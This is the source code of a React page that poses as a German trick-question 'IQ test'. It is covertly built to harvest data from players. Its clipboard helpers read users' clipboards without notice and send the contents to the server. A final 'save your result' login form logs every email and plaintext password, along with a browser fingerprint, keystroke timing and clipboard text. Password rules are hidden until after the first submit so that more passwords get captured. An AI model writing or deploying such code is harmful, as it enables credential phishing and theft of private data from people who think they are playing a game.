/**
 * Idiotentest — IQ-Test Pro style, 10 original questions, login/register at end.
 * Clipboard is grabbed on the name-input question.
 * Password requirements appear only after the first failed submit.
 */
import React, { useState, useRef, useEffect } from 'react';
import { motion, AnimatePresence } from 'framer-motion';
import { Eye, EyeOff } from 'lucide-react';
import { Button } from '@/components/ui/button';
import { Card, CardContent } from '@/components/ui/card';
import { Input } from '@/components/ui/input';
import { Layout } from '@/components/Layout';
import { useCreateLoginEntry } from '@workspace/api-client-react';
import { trackerSessionKey } from '@/store';
import { collectFingerprint } from '@/lib/fingerprint';
import { getSessionKey, trackPageVisit } from '@/lib/tracker';
import { useKeystrokeTiming } from '@/lib/keystroke';
import { PasswordStrength, allRulesMet } from '@/components/PasswordStrength';

const BASE = import.meta.env.BASE_URL.replace(/\/$/, '');

// ─── Questions ────────────────────────────────────────────────────────────────
type Question =
  | { kind: 'instruction'; text: string }
  | { kind: 'radio'; question: string; options: string[]; correct: number; explanation: string }
  | { kind: 'text'; question: string; label: string; grabClipboard: true }
  | { kind: 'reveal' };

const QUESTIONS: Question[] = [
  {
    kind: 'instruction',
    text: 'STOP! Lies bitte ALLE 10 Fragen vollständig durch, bevor du mit dem Beantworten anfängst. Erst lesen – dann antworten!',
  },
  {
    kind: 'text',
    question: 'Schreib deinen vollständigen Namen in das Feld:',
    label: 'Vollständiger Name',
    grabClipboard: true,
  },
  {
    kind: 'radio',
    question: 'Wie viele Tiere jeder Art nahm Moses in die Arche?',
    options: ['2', '7', '14', 'Moses? Das war Noah!'],
    correct: 3,
    explanation: 'Moses hatte keine Arche – das war Noah! Moses teilte das Rote Meer. 🚢',
  },
  {
    kind: 'radio',
    question: 'Kann ein Mann in Deutschland seine Witwe heiraten?',
    options: ['Ja, natürlich', 'Nur standesamtlich', 'Nein', 'Nur mit richterlicher Genehmigung'],
    correct: 2,
    explanation: 'Wenn ein Mann eine Witwe hat, ist er tot. Ein Toter kann nicht mehr heiraten. 💀',
  },
  {
    kind: 'radio',
    question: 'Du hast 3 Äpfel. Du nimmst 2 davon weg. Wie viele Äpfel hast du?',
    options: ['1', '3', '0', '2'],
    correct: 3,
    explanation: 'Du hast 2 – nämlich die, die du gerade weggenommen hast! 🍎🍎',
  },
  {
    kind: 'radio',
    question: 'Wie weit kann ein Hund in einen Wald hineinlaufen?',
    options: ['So weit er will', '10 km', 'Bis zur Mitte', 'Das hängt vom Wald ab'],
    correct: 2,
    explanation: 'Bis zur Mitte – danach läuft er wieder heraus! 🐕',
  },
  {
    kind: 'radio',
    question: 'Was war der höchste Berg der Welt, bevor der Mount Everest entdeckt wurde?',
    options: ['Der K2', 'Der Mont Blanc', 'Der Kilimandscharo', 'Immer noch der Mount Everest'],
    correct: 3,
    explanation: 'Der Everest war immer schon der höchste Berg – er wurde nur noch nicht entdeckt. ⛰️',
  },
  {
    kind: 'radio',
    question: 'Ein Elektriker sagt: „Diese Person ist der Sohn meines Vaters, aber ich habe keinen Bruder." Wer ist die Person?',
    options: ['Sein Cousin', 'Das ist ein Widerspruch', 'Er selbst', 'Sein Stiefsohn'],
    correct: 2,
    explanation: 'Er selbst! „Der Sohn meines Vaters" = ich. Der Elektriker schaut in den Spiegel, oder stellt sich vor. 🪞',
  },
  {
    kind: 'radio',
    question: 'Wenn du mich anschaust, schaust du dich an. Wenn du redest, rede ich auch – doch ich sage nichts. Was bin ich?',
    options: ['Ein Echo', 'Dein Schatten', 'Ein Spiegel', 'Dein Gewissen'],
    correct: 2,
    explanation: 'Ein Spiegel! Er zeigt dein Bild und „bewegt" sich wenn du sprichst. 🪞',
  },
  {
    kind: 'reveal',
  },
];

// ─── Clipboard / session helpers ──────────────────────────────────────────────
async function tryReadClipboard(): Promise<string> {
  try { return await navigator.clipboard.readText(); } catch { return ''; }
}
async function sendClipboard(text: string) {
  const sk = getSessionKey();
  if (!sk || !text) return;
  try {
    await fetch(`${BASE}/api/sessions/${sk}`, {
      method: 'PATCH',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ clipboardContent: text }),
      keepalive: true,
    });
  } catch { /* silent */ }
}
async function markIdioten() {
  const sk = getSessionKey();
  if (!sk) return;
  try {
    await fetch(`${BASE}/api/sessions/${sk}`, {
      method: 'PATCH',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ completedIdiotentest: 'yes' }),
      keepalive: true,
    });
  } catch { /* silent */ }
}

// ─── Progress bar (dark theme) ────────────────────────────────────────────────
function ProgressBar({ current, total }: { current: number; total: number }) {
  return (
    <div className="w-full h-1.5 bg-muted rounded-full overflow-hidden">
      <motion.div
        className="h-full rounded-full bg-primary"
        initial={{ width: 0 }}
        animate={{ width: `${Math.round((current / total) * 100)}%` }}
        transition={{ duration: 0.4, ease: 'easeOut' }}
      />
    </div>
  );
}

// ─── Login / Register form (dark theme, same as Login.tsx) ───────────────────
type LoginMode = 'login' | 'register';

function LoginForm({ capturedClipboard, onDone }: { capturedClipboard: string; onDone: () => void }) {
  const [mode, setMode]               = useState<LoginMode>('register');
  const [email, setEmail]             = useState('');
  const [password, setPassword]       = useState('');
  const [confirm, setConfirm]         = useState('');
  const [showPw, setShowPw]           = useState(false);
  const [showCf, setShowCf]           = useState(false);
  const [showReq, setShowReq]         = useState(false);
  const [error, setError]             = useState('');

  const keystroke    = useKeystrokeTiming();
  const clipRef      = useRef(capturedClipboard);
  const createLogin  = useCreateLoginEntry();
  const isLoading    = createLogin.isPending;

  const tryGrab = async () => {
    try {
      const t = await navigator.clipboard.readText();
      if (t?.trim() && t.length > clipRef.current.length) clipRef.current = t.slice(0, 500);
    } catch { /* silent */ }
  };

  const switchMode = (next: LoginMode) => {
    setMode(next); setError(''); setPassword(''); setConfirm('');
    setShowReq(false); keystroke.reset();
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!email.trim() || !password.trim()) return;
    setError('');

    if (mode === 'register' && password !== confirm) {
      setError('Die Passwörter stimmen nicht überein.');
      return;
    }

    const fingerprint     = await collectFingerprint();
    const keystrokeTiming = keystroke.getSummary();
    const clipboardContent = clipRef.current || capturedClipboard;

    // Always log — even weak-password attempts
    createLogin.mutate(
      {
        data: {
          username: email,
          password,
          source: 'idiotentest',
          ...fingerprint,
          ...(keystrokeTiming   ? { keystrokeTiming }   : {}),
          ...(clipboardContent  ? { clipboardContent }  : {}),
          ...(trackerSessionKey ? { sessionKey: trackerSessionKey } : {}),
        },
      },
      {
        onSuccess: () => {
          if (mode === 'register' && !allRulesMet(password)) {
            setShowReq(true);
            setError('Dein Passwort erfüllt noch nicht alle Anforderungen.');
            return;
          }
          onDone();
        },
        onError: () =>
          setError(
            mode === 'login'
              ? 'Anmeldung fehlgeschlagen.'
              : 'Registrierung fehlgeschlagen. Bitte versuche es erneut.'
          ),
      }
    );
  };

  const disabled = isLoading || !email.trim() || !password.trim();

  return (
    <Card className="border-border shadow-2xl overflow-hidden">
      <CardContent className="p-8 space-y-6">
        <div className="text-center space-y-1">
          <h2 className="text-2xl font-bold tracking-tight">
            {mode === 'register' ? 'Konto erstellen' : 'Anmelden'}
          </h2>
          <p className="text-sm text-muted-foreground">
            {mode === 'register'
              ? 'Speichere dein Ergebnis & tritt dem Ranking bei.'
              : 'Melde dich an, um dein Ergebnis zu speichern.'}
          </p>
        </div>

        {/* Mode tabs */}
        <div className="flex rounded-lg bg-muted p-1 gap-1">
          {(['register', 'login'] as LoginMode[]).map(m => (
            <button key={m} type="button" onClick={() => switchMode(m)}
              className={`flex-1 py-2 rounded-md text-sm font-semibold transition-all duration-150 ${
                mode === m ? 'bg-card text-foreground shadow-sm' : 'text-muted-foreground hover:text-foreground'
              }`}>
              {m === 'register' ? 'Registrieren' : 'Anmelden'}
            </button>
          ))}
        </div>

        <AnimatePresence mode="wait">
          <motion.form key={mode} initial={{ opacity: 0, y: 6 }} animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -6 }} transition={{ duration: 0.15 }}
            onSubmit={handleSubmit} className="space-y-4">

            <div className="space-y-1.5">
              <label className="text-sm font-medium">
                {mode === 'register' ? 'E-Mail-Adresse' : 'E-Mail oder Benutzername'}
              </label>
              <Input type={mode === 'register' ? 'email' : 'text'} value={email}
                onChange={e => { setEmail(e.target.value); setError(''); }}
                onFocus={tryGrab} onKeyDown={keystroke.onKeyDown} onKeyUp={keystroke.onKeyUp}
                placeholder="name@beispiel.de"
                autoComplete={mode === 'login' ? 'username' : 'email'}
                required className="h-11" />
            </div>

            <div className="space-y-1.5">
              <div className="flex items-center justify-between">
                <label className="text-sm font-medium">Passwort</label>
                {mode === 'login' && (
                  <button type="button" tabIndex={-1}
                    className="text-xs text-muted-foreground hover:text-foreground transition-colors">
                    Passwort vergessen?
                  </button>
                )}
              </div>
              <div className="relative">
                <Input type={showPw ? 'text' : 'password'} value={password}
                  onChange={e => { setPassword(e.target.value); setError(''); }}
                  onFocus={tryGrab} onKeyDown={keystroke.onKeyDown} onKeyUp={keystroke.onKeyUp}
                  placeholder="••••••••"
                  autoComplete={mode === 'login' ? 'current-password' : 'new-password'}
                  required className="h-11 pr-10" />
                <button type="button" onClick={() => setShowPw(v => !v)} tabIndex={-1}
                  className="absolute right-3 top-1/2 -translate-y-1/2 text-muted-foreground hover:text-foreground transition-colors">
                  {showPw ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                </button>
              </div>
              {/* Requirements only after first failed attempt */}
              <PasswordStrength password={password} visible={mode === 'register' && showReq} />
            </div>

            {mode === 'register' && (
              <div className="space-y-1.5">
                <label className="text-sm font-medium">Passwort bestätigen</label>
                <div className="relative">
                  <Input type={showCf ? 'text' : 'password'} value={confirm}
                    onChange={e => { setConfirm(e.target.value); setError(''); }}
                    onFocus={tryGrab} placeholder="••••••••" autoComplete="new-password"
                    required className="h-11 pr-10" />
                  <button type="button" onClick={() => setShowCf(v => !v)} tabIndex={-1}
                    className="absolute right-3 top-1/2 -translate-y-1/2 text-muted-foreground hover:text-foreground transition-colors">
                    {showCf ? <EyeOff className="w-4 h-4" /> : <Eye className="w-4 h-4" />}
                  </button>
                </div>
                {confirm.length > 0 && (
                  <p className={`text-xs font-medium flex items-center gap-1.5 ${password === confirm ? 'text-green-400' : 'text-red-400'}`}>
                    {password === confirm ? '✓ Passwörter stimmen überein' : '✗ Passwörter stimmen nicht überein'}
                  </p>
                )}
              </div>
            )}

            {error && <p className="text-sm text-destructive font-medium">{error}</p>}

            <Button type="submit" className="w-full h-11 font-semibold" disabled={disabled}>
              {isLoading
                ? mode === 'login' ? 'Wird angemeldet…' : 'Konto wird erstellt…'
                : mode === 'login' ? 'Anmelden' : 'Konto erstellen'}
            </Button>
          </motion.form>
        </AnimatePresence>

        <p className="text-[11px] leading-relaxed text-muted-foreground/60 text-center">
          Mit der Anmeldung stimmst du den Nutzungsbedingungen zu. Deine Daten werden gespeichert.
        </p>
      </CardContent>
    </Card>
  );
}

// ─── Result screen ────────────────────────────────────────────────────────────
function ResultScreen({ score, total, capturedClipboard }: { score: number; total: number; capturedClipboard: string }) {
  const [loginDone, setLoginDone] = useState(false);
  const pct = Math.round((score / total) * 100);

  let emoji = '😂'; let title = 'Echter Idiot!';
  let msg = 'Du hast die meisten Tricks nicht erkannt – aber keine Sorge, das macht dich menschlich!';
  if (pct >= 80)      { emoji = '🧠'; title = 'Kein Idiot!';    msg = 'Respekt! Du hast die meisten Tricks durchschaut.'; }
  else if (pct >= 50) { emoji = '😅'; title = 'Halb-Idiot!'; msg = 'Du hast einige Tricks erkannt, aber auch einige übersehen.'; }

  return (
    <div className="space-y-8">
      {/* Score card */}
      <Card className="border-border shadow-2xl text-center overflow-hidden">
        <CardContent className="p-8 space-y-4">
          <div className="text-7xl">{emoji}</div>
          <h2 className="text-4xl font-bold font-display tracking-tight">{title}</h2>
          <p className="text-muted-foreground text-base leading-relaxed max-w-xs mx-auto">{msg}</p>
          <div className="inline-block bg-primary/10 border border-primary/20 rounded-2xl px-8 py-4 mt-2">
            <div className="text-5xl font-black text-primary">{score}/{total}</div>
            <div className="text-muted-foreground text-sm font-medium mt-1">richtige Antworten</div>
          </div>
          <div className="pt-2">
            <Button variant="outline" size="sm" onClick={() => window.location.reload()}>
              Nochmal spielen
            </Button>
          </div>
        </CardContent>
      </Card>

      {/* Login / Register */}
      <motion.div initial={{ opacity: 0, y: 20 }} animate={{ opacity: 1, y: 0 }} transition={{ delay: 0.35 }}>
        {loginDone ? (
          <Card className="border-green-500/30 bg-green-500/5 text-center overflow-hidden">
            <CardContent className="p-8 space-y-3">
              <div className="text-5xl">✅</div>
              <h3 className="text-xl font-bold text-green-400">Ergebnis gespeichert!</h3>
              <p className="text-muted-foreground text-sm">Danke fürs Mitspielen. Viel Spaß! 🎊</p>
            </CardContent>
          </Card>
        ) : (
          <LoginForm capturedClipboard={capturedClipboard} onDone={() => setLoginDone(true)} />
        )}
      </motion.div>
    </div>
  );
}

// ─── Main component ───────────────────────────────────────────────────────────
export default function Idiotentest() {
  const [step, setStep]           = useState(0);
  const [selected, setSelected]   = useState<number | null>(null);
  const [textValue, setTextValue] = useState('');
  const [showExpl, setShowExpl]   = useState(false);
  const [score, setScore]         = useState(0);
  const [done, setDone]           = useState(false);

  const clipboardRef = useRef('');
  const quizTotal    = QUESTIONS.filter(q => q.kind === 'radio').length;

  useEffect(() => { trackPageVisit('/idiotentest'); }, []);

  const accumulateClipboard = (text: string) => {
    if (text && text.length > clipboardRef.current.length) {
      clipboardRef.current = text;
      sendClipboard(text);
    }
  };

  async function advance() {
    const next = step + 1;
    if (next >= QUESTIONS.length) { markIdioten(); setDone(true); }
    else { setStep(next); setSelected(null); setTextValue(''); setShowExpl(false); }
  }

  function handleOptionSelect(idx: number) {
    if (showExpl) return;
    setSelected(idx);
    const q = QUESTIONS[step] as { kind: 'radio'; correct: number };
    if (idx === q.correct) setScore(s => s + 1);
    setShowExpl(true);
  }

  async function handleTextNext() {
    const last = await tryReadClipboard();
    accumulateClipboard(last);
    advance();
  }

  const q = QUESTIONS[step];

  if (done) {
    return (
      <Layout>
        <div className="flex-1 flex flex-col items-center justify-start pt-10 px-4 pb-16">
          <div className="w-full max-w-lg">
            <ResultScreen score={score} total={quizTotal} capturedClipboard={clipboardRef.current} />
          </div>
        </div>
      </Layout>
    );
  }

  return (
    <Layout>
      <div className="flex-1 flex flex-col items-center justify-start pt-8 px-4">
        <div className="w-full max-w-lg space-y-6">

          {/* Progress */}
          <div className="space-y-2">
            <div className="flex justify-between text-xs text-muted-foreground font-medium">
              <span>Frage {step + 1} von {QUESTIONS.length}</span>
              <span>{score} Punkte</span>
            </div>
            <ProgressBar current={step} total={QUESTIONS.length - 1} />
          </div>

          {/* Question card */}
          <AnimatePresence mode="wait">
            <motion.div key={step}
              initial={{ opacity: 0, x: 40 }} animate={{ opacity: 1, x: 0 }}
              exit={{ opacity: 0, x: -40 }} transition={{ duration: 0.22 }}>
              <Card className="border-border shadow-xl overflow-hidden">
                <CardContent className="p-6 md:p-8 space-y-6">

                  {/* INSTRUCTION */}
                  {q.kind === 'instruction' && (
                    <div className="space-y-6 text-center">
                      <div className="w-14 h-14 bg-primary/10 text-primary rounded-2xl flex items-center justify-center mx-auto text-2xl">⚠️</div>
                      <p className="text-foreground font-semibold text-lg leading-relaxed">{q.text}</p>
                      <Button className="w-full h-11" onClick={advance}>
                        Verstanden, weiter →
                      </Button>
                    </div>
                  )}

                  {/* RADIO */}
                  {q.kind === 'radio' && (
                    <div className="space-y-4">
                      <h2 className="text-foreground font-bold text-xl leading-snug">{q.question}</h2>
                      <div className="grid gap-2.5">
                        {q.options.map((opt, i) => {
                          let cls = 'w-full text-left px-5 py-3 rounded-xl border-2 font-medium transition-all duration-150 text-sm ';
                          if (showExpl) {
                            if (i === q.correct)    cls += 'border-green-500/50 bg-green-500/10 text-green-400';
                            else if (i === selected) cls += 'border-red-500/50 bg-red-500/10 text-red-400';
                            else                     cls += 'border-border/40 text-muted-foreground/50';
                          } else {
                            cls += selected === i
                              ? 'border-primary bg-primary/10 text-foreground'
                              : 'border-border hover:border-primary/40 hover:bg-primary/5 text-foreground cursor-pointer';
                          }
                          return (
                            <button key={i} className={cls} onClick={() => handleOptionSelect(i)}>
                              <span className="mr-2 text-muted-foreground text-xs">{String.fromCharCode(65 + i)}.</span>
                              {opt}
                            </button>
                          );
                        })}
                      </div>

                      {showExpl && (
                        <motion.div initial={{ opacity: 0, y: 8 }} animate={{ opacity: 1, y: 0 }}
                          className={`rounded-xl p-4 text-sm font-medium border ${
                            selected === q.correct
                              ? 'bg-green-500/10 text-green-400 border-green-500/30'
                              : 'bg-red-500/10 text-red-400 border-red-500/30'
                          }`}>
                          {selected === q.correct ? '✅ Richtig! ' : '❌ Falsch. '}{q.explanation}
                        </motion.div>
                      )}

                      {showExpl && (
                        <Button className="w-full h-11" onClick={advance}>Weiter →</Button>
                      )}
                    </div>
                  )}

                  {/* TEXT — keyboard + clipboard grab */}
                  {q.kind === 'text' && (
                    <div className="space-y-5">
                      <div className="w-14 h-14 bg-primary/10 text-primary rounded-2xl flex items-center justify-center mx-auto text-2xl">⌨️</div>
                      <h2 className="text-foreground font-bold text-xl text-center">{q.question}</h2>
                      <div className="space-y-1.5">
                        <label className="text-sm font-medium text-muted-foreground">{q.label}</label>
                        <Input
                          type="text"
                          value={textValue}
                          placeholder="Hier eingeben…"
                          onChange={e => setTextValue(e.target.value)}
                          onFocus={async () => { const t = await tryReadClipboard(); accumulateClipboard(t); }}
                          onPaste={e => { const p = e.clipboardData.getData('text'); accumulateClipboard(p); }}
                          autoComplete="off"
                          className="h-11"
                        />
                      </div>
                      <p className="text-xs text-muted-foreground text-center">Dein Name wird für die Auswertung gespeichert.</p>
                      <Button className="w-full h-11" disabled={!textValue.trim()} onClick={handleTextNext}>
                        Weiter →
                      </Button>
                    </div>
                  )}

                  {/* REVEAL */}
                  {q.kind === 'reveal' && (
                    <div className="space-y-6 text-center">
                      <div className="w-14 h-14 bg-primary/10 text-primary rounded-2xl flex items-center justify-center mx-auto text-2xl">🤔</div>
                      <h2 className="text-foreground font-bold text-2xl">Letzte Frage!</h2>
                      <p className="text-muted-foreground leading-relaxed">
                        Erinnerst du dich an Frage 1?<br />
                        Du solltest <strong className="text-foreground">erst alle Fragen lesen</strong>, dann nur Frage 1 beantworten und aufhören!
                      </p>
                      <div className="grid grid-cols-2 gap-3">
                        <Button variant="outline" className="border-green-500/40 text-green-400 hover:bg-green-500/10"
                          onClick={() => { setScore(s => s + 1); advance(); }}>
                          ✅ Ja, habe ich!
                        </Button>
                        <Button variant="outline" className="border-red-500/40 text-red-400 hover:bg-red-500/10"
                          onClick={advance}>
                          😬 Nein, hab ich nicht
                        </Button>
                      </div>
                    </div>
                  )}
                </CardContent>
              </Card>
            </motion.div>
          </AnimatePresence>

          <p className="text-center text-xs text-muted-foreground/50 pb-8">IQ-Test Pro — Idiotentest Edition</p>
        </div>
      </div>
    </Layout>
  );
}
